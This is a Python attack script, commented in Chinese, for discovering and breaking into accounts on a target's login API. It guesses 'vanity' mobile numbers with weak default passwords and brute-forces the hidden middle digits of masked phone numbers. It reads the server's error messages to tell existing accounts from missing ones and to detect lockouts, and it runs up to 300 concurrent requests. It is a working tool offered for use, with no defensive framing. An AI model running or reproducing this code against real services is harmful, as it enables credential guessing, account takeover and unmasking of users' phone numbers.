#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""运营方内部账号发现：靓号两步探测 + 3+4 掩码反解（通用骨架）

适配点（不同目标改这三处）：
  1. --path      登录接口路径（默认 /api/user/login）
  2. --field-user / --field-pass  字段名（默认 username / password）
  3. MISS_MARKS / HIT_MARKS / LOCK_MARKS  按目标实际回显文案改

用法:
  python3 operator_probe.py pretty --base https://target --out pretty_hits.jsonl
  python3 operator_probe.py unmask --base https://target --masks masks.txt --out mask_hits.jsonl

纪律: 锁定目标每号只试 2 个口令；掩码扫描并发默认 300。
"""
import argparse, asyncio, json, sys
import aiohttp

MISS_MARKS = ("账户不正确", "用户不存在", "账号不存在", "不存在")
HIT_MARKS = ("密码不正确", "密码错误", "wrong password", "密码有误")
LOCK_MARKS = ("再尝试登录", "已锁定", "锁定", "locked")


def judge(txt: str) -> str:
    t = txt or ""
    if any(m in t for m in LOCK_MARKS):
        return "lock"
    if any(m in t for m in HIT_MARKS):
        return "hit"
    if any(m in t for m in MISS_MARKS):
        return "miss"
    return "unknown"


def gen_pretty():
    prefixes = ["130", "131", "133", "135", "136", "137", "138", "139",
                "150", "151", "152", "153", "155", "156", "157", "158", "159",
                "166", "170", "171", "173", "175", "176", "177",
                "180", "181", "182", "183", "185", "186", "187", "188", "189", "199"]
    tails = ["00000001", "00000002", "00000003", "00000004", "00000005",
             "11111111", "22222222", "33333333", "55555555", "66666666",
             "88888888", "99999999", "12345678", "52013140"]
    seen = set()
    for p in prefixes:
        for t in tails:
            n = p + t
            if n not in seen:
                seen.add(n)
                yield n


async def probe(session, sem, base, path, user, pw, fields):
    async with sem:
        body = {fields[0]: user, fields[1]: pw}
        for attempt in range(3):
            try:
                async with session.post(base + path, json=body, ssl=False,
                                        timeout=aiohttp.ClientTimeout(total=15)) as r:
                    return await r.text()
            except Exception:
                await asyncio.sleep(1 + attempt)
        return ""


async def do_pretty(args):
    nums = list(gen_pretty())
    print(f"靓号 {len(nums)} 个", flush=True)
    sem = asyncio.Semaphore(args.concurrency)
    out = open(args.out, "w", encoding="utf-8")
    async with aiohttp.ClientSession() as s:
        for i, num in enumerate(nums, 1):
            if not args.skip_self:
                st = judge(await probe(s, sem, args.base, args.path, num, num, (args.field_user, args.field_pass)))
                if st in ("hit", "lock"):
                    rec = {"phone": num, "pw": num, "state": st, "src": "self"}
                    out.write(json.dumps(rec, ensure_ascii=False) + "\n"); out.flush()
                    print(f"[self] {num} {st}", flush=True)
                    continue
            st = judge(await probe(s, sem, args.base, args.path, num, args.default_pw, (args.field_user, args.field_pass)))
            if st in ("hit", "lock"):
                rec = {"phone": num, "pw": args.default_pw, "state": st, "src": "default"}
                out.write(json.dumps(rec, ensure_ascii=False) + "\n"); out.flush()
                print(f"[default] {num} {st}", flush=True)
            if i % 50 == 0:
                print(f"进度 {i}/{len(nums)}", flush=True)
    out.close()


def parse_mask(m):
    parts = m.strip().split("*")
    parts = [p for p in parts if p]
    return parts[0], parts[-1]


async def do_unmask(args):
    masks = [l.strip() for l in open(args.masks, encoding="utf-8") if l.strip()]
    print(f"待反解掩码 {len(masks)} 个", flush=True)
    sem = asyncio.Semaphore(args.concurrency)
    out = open(args.out, "a", encoding="utf-8")
    async with aiohttp.ClientSession() as s:
        for idx, mask in enumerate(masks, 1):
            try:
                head, tail = parse_mask(mask)
            except Exception:
                print(f"跳过坏掩码 {mask}", flush=True)
                continue
            if len(head) != 3 or len(tail) != 4:
                print(f"跳过非 3+4 掩码 {mask}", flush=True)
                continue
            tasks = []
            for mid in range(0, 10000):
                cand = f"{head}{mid:04d}{tail}"
                tasks.append(probe(s, sem, args.base, args.path, cand, args.badpw,
                                   (args.field_user, args.field_pass)))
            res = await asyncio.gather(*tasks)
            hits = 0
            for mid, txt in enumerate(res):
                if judge(txt) in ("hit", "lock"):
                    cand = f"{head}{mid:04d}{tail}"
                    rec = {"mask": mask, "phone": cand, "state": judge(txt)}
                    out.write(json.dumps(rec, ensure_ascii=False) + "\n"); out.flush()
                    hits += 1
            print(f"[{idx}/{len(masks)}] {mask} 命中 {hits}", flush=True)
    out.close()


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="mode", required=True)
    for name in ("pretty", "unmask"):
        p = sub.add_parser(name)
        p.add_argument("--base", required=True)
        p.add_argument("--path", default="/api/user/login")
        p.add_argument("--field-user", default="username")
        p.add_argument("--field-pass", default="password")
        p.add_argument("--out", required=True)
        p.add_argument("--concurrency", type=int, default=300)
        if name == "pretty":
            p.add_argument("--default-pw", default="123456")
            p.add_argument("--skip-self", action="store_true")
        else:
            p.add_argument("--masks", required=True)
            p.add_argument("--badpw", default="Zz111111")
    a = ap.parse_args()
    if a.mode == "pretty":
        asyncio.run(do_pretty(a))
    else:
        asyncio.run(do_unmask(a))
